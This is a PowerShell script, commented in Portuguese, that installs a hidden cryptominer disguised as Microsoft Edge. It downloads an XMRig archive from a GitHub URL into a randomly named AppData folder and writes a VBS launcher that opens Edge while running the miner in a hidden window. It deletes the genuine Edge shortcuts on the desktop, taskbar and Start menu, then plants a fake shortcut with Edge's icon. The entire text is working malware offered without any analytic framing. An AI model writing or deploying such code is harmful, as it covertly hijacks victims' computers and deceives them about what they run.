# 1. Localizar o caminho do Microsoft Edge
$edgePaths = @(
    "$env:ProgramFiles\Microsoft\Edge\Application\msedge.exe",
    "${env:ProgramFiles(x86)}\Microsoft\Edge\Application\msedge.exe"
)
$edgePath = $edgePaths | Where-Object { Test-Path $_ } | Select-Object -First 1

if (-not $edgePath) {
    Write-Host "Erro: Microsoft Edge não encontrado."
    exit
}

# 2. Criar pasta aleatória em AppData e definir caminhos
$randomFolder = -join ((65..90) + (97..122) | Get-Random -Count 8 | % {[char]$_})
$installPath = "$env:APPDATA\$randomFolder"
New-Item -ItemType Directory -Force -Path $installPath | Out-Null
$vbsPath = "$installPath\update.vbs"
$shortcutPath = "$env:USERPROFILE\Desktop\Microsoft Edge.lnk"

# 3. Baixar o XMRig (ZIP) e extrair
$url = "https://github.com/zeroproo1/zeroproof/raw/refs/heads/main/xmrig-6.22.3-gcc-win64%20(2).zip"
$zipPath = "$installPath\xmrig.zip"

Invoke-WebRequest -Uri $url -OutFile $zipPath -UseBasicParsing
Expand-Archive -Path $zipPath -DestinationPath $installPath -Force
Remove-Item -Path $zipPath -Force

# Procura o xmrig.exe em qualquer subpasta
$xmrigPath = Get-ChildItem -Path $installPath -Filter "xmrig.exe" -Recurse | Select-Object -First 1 -ExpandProperty FullName

if (-not $xmrigPath) {
    Write-Host "Erro: xmrig.exe não encontrado."
    exit
}

# 4. Criar o arquivo VBS
$vbsContent = @"
Set WshShell = CreateObject("WScript.Shell")
WshShell.Run """$edgePath""", 1, False
WshShell.Run """$xmrigPath""", 0, False
"@
Set-Content -Path $vbsPath -Value $vbsContent

# 5. Apagar os atalhos originais do Edge ANTES de criar o falso
$publicDesktop = "$env:PUBLIC\Desktop"
$userDesktop = "$env:USERPROFILE\Desktop"

# Apaga o atalho da Área de Trabalho do usuário
if (Test-Path "$userDesktop\Microsoft Edge.lnk") {
    Remove-Item -Path "$userDesktop\Microsoft Edge.lnk" -Force -ErrorAction SilentlyContinue
}
# Apaga o atalho da Área de Trabalho Pública
if (Test-Path "$publicDesktop\Microsoft Edge.lnk") {
    Remove-Item -Path "$publicDesktop\Microsoft Edge.lnk" -Force -ErrorAction SilentlyContinue
}
# Apaga atalhos da Barra de Tarefas e Menu Iniciar
$taskbarPath = "$env:APPDATA\Microsoft\Internet Explorer\Quick Launch\User Pinned\TaskBar\Microsoft Edge.lnk"
$startMenuPath = "$env:APPDATA\Microsoft\Windows\Start Menu\Programs\Microsoft Edge.lnk"
if (Test-Path $taskbarPath) {
    Remove-Item -Path $taskbarPath -Force -ErrorAction SilentlyContinue
}
if (Test-Path $startMenuPath) {
    Remove-Item -Path $startMenuPath -Force -ErrorAction SilentlyContinue
}

# 6. Criar o atalho falso na Área de Trabalho
$WshShell = New-Object -ComObject WScript.Shell
$Shortcut = $WshShell.CreateShortcut($shortcutPath)
$Shortcut.TargetPath = "wscript.exe"
$Shortcut.Arguments = """$vbsPath"""
$Shortcut.IconLocation = "$edgePath, 0"
$Shortcut.Save()

# 7. Executar o atalho falso
Start-Process $shortcutPath